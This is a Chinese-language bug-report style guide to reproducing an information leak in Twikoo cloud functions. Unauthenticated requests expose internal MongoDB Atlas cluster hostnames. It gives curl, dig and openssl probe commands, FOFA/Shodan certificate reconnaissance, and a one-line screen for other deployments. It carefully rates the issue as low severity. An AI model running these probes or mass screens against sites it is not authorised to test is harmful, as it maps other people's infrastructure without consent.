# Twikoo 云函数未认证错误响应泄露内部 MongoDB Atlas 集群地址

## 一、适用面 / 前置条件
- 目标为 Twikoo 评论系统后端（云函数形态，典型 Vercel / 边缘 Serverless 部署，路由为根路径 `/`，POST JSON `{"event":"..."}`）。
- 无需任何凭据、Cookie、Turnstile。
- **关键前提**：这类站点常出现「主域正常但 twikoo 子域记录被删」的情况。公共 DNS 查不到时必须先拿到边缘 IP，再用 `--resolve` 指定 SNI 直连。
- 取边缘 IP 的常规手段：FOFA/Shodan 按 `cert="twikoo.<domain>"` 或 `domain="<domain>"` 查历史解析与证书绑定 IP；也可从历史 DNS（SecurityTrails / crt.sh / web.archive 快照）回溯。

## 二、复现步骤

### 0) 先确认域名是否还有解析
```bash
dig +short twikoo.<domain>; dig +short A twikoo.<domain>
# NXDOMAIN / 空 = 记录已删，走 --resolve 直连模式（本例即如此）
```

### 1) 主判据：匿名 GET 根路径即回吐数据库主机名
```bash
curl -sS -k --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  --resolve twikoo.<domain>:443:<EDGE_IP> -D - \
  'https://twikoo.<domain>/'
```
**期望（阳性）**：
```
HTTP/2 200
server: <边缘平台标识>
content-type: application/json; charset=utf-8
content-length: 86

{"code":1000,"message":"querySrv ENOTFOUND _mongodb._tcp.<project>.<cluster>.mongodb.net"}
```
判据三条同时成立：① HTTP 200；② `application/json`；③ body 是 `code:1000` + 未包装的 Node/MongoDB 驱动原始异常串（`querySrv ENOTFOUND _mongodb._tcp.*.mongodb.net` / `ECONNREFUSED` / `ServerSelectionTimeout` / `Authentication failed` 等同族形态）。

### 2) 证明是「函数级未捕获异常」而非针对某条业务路由
```bash
# 路径无关
for p in / /admin /login /health /version /robots.txt /api/index /zzq-random-123; do
  curl -sS -k --noproxy '*' --resolve twikoo.<domain>:443:<EDGE_IP> \
    -o /dev/null -w "$p -> %{http_code} %{size_download}\n" "https://twikoo.<domain>$p"
done

# 事件无关（POST JSON）
curl -sS -k --noproxy '*' --resolve twikoo.<domain>:443:<EDGE_IP> \
  -H 'Content-Type: application/json' -X POST -d '{"event":"GET_CONFIG"}' \
  'https://twikoo.<domain>/'
```
判据：所有路径 / 所有 event（GET_CONFIG、GET_FUNC_VERSION、GET_COMMENTS、LOGIN、SET_ADMIN_PASS、COMMENT_SUBMIT、UPLOAD、GET_CAPTCHA、未知 event…）返回**逐字节相同**的错误体；只有畸形 JSON 回 400 空体。→ 错误发生在建连/查询阶段，早于 event 分发，且无 try/catch 包装。

### 3) 证明泄露串不是伪造 / 网关串包（必做，防假阳性）
```bash
# a) TLS 证书确权：该 IP 是否真为此域名的边缘节点
timeout 15 openssl s_client -connect <EDGE_IP>:443 -servername twikoo.<domain> </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
# 期望 subject=CN=twikoo.<domain>；对照：随机 SNI 在该 IP 上应被 RST

# b) SRV 命名空间核验（格式必须为 _mongodb._tcp.<cluster>.<project>.mongodb.net）
dig +noall +answer +authority @1.1.1.1 SRV _mongodb._tcp.<project>.<cluster>.mongodb.net
# 参照：Atlas 的 SRV 记录 TTL 60、指向 *.mongodb.net；只剩 mongodb.net 的 SOA = 项目已被删除（NXDOMAIN）
# 建议 8.8.8.8 / 9.9.9.9 / 208.67.222.222 多路复核，排除单解析器污染
```

### 4) 历史对照（证明该服务曾正常、当前为退化态）
```bash
# 取 archive.org 快照，正常态应为：
# {"code":100,"message":"Twikoo 云函数运行正常，请参考 https://twikoo.js.org/frontend.html 完成前端的配置","version":"1.6.39"}
```

## 三、判读与影响边界（勿夸大）
- **成立**：基础设施信息暴露 —— 内部 MongoDB Atlas 项目名/集群名（`<project>.<cluster>.mongodb.net`）、云厂商与区域归属线索，可用于云资产归属定位、横向资产测绘、社工/供应链线索。
- **不成立（除非另有证据）**：数据库权限。Atlas SRV 主机名不含口令，且此类站点多半项目早已删除（全域 NXDOMAIN）。**拿到主机名 ≠ 拿到数据库**，落报告时按 info 级写。
- 若 SRV 仍可解析：可进一步 `dig SRV` 取三节点 `host:port`，但 MongoDB Atlas 默认强制 TLS + IP Access List + SCRAM，无口令仍进不去；不要在此投入爆破预算。

## 四、失败/阴性常见原因
1. **直接 `curl https://twikoo.<domain>/` 失败** → 子域记录已删（NXDOMAIN）或边缘 IP 已变更。必须 `--resolve` 钉 IP；IP 用证书搜索（FOFA `cert="twikoo.<domain>"`）现查，别抄旧值。
2. **走本机/平台代理得到 TLS 错误或 403** → 边缘平台按 SNI/IP 分流，必须 `--noproxy '*'` 直连。
3. **返回 `{"code":100,...}` 正常体** → 该实例数据库连得上，本漏洞不成立（不是所有 Twikoo 都泄露）。
4. **返回 HTML 错误页 / 502 / 平台级错误** → 打到了 CDN/WAF 而不是函数本身；换边缘 IP 或改用 `--resolve` 指定源站。
5. **只有某一条路径报错** → 那是业务错误，不是本漏洞；必须验证「路径无关 + event 无关 + 逐字节同形」。
6. **SRV 查不到不要急着判泄露为假** → 泄露为真（历史存在）与当前可解析是两件事；用证书 + archive 快照佐证。

## 五、同类目标快速筛查（一条命令级）
对任何 Twikoo 部署：`curl -sS -k --noproxy '*' https://twikoo.<domain>/ -w '\n%{http_code} %{size_download}\n'` → 若 body 含 `querySrv` / `ENOTFOUND _mongodb._tcp` / `MongoServerSelectionError` 即命中，随后按第 3 步做真实性核验。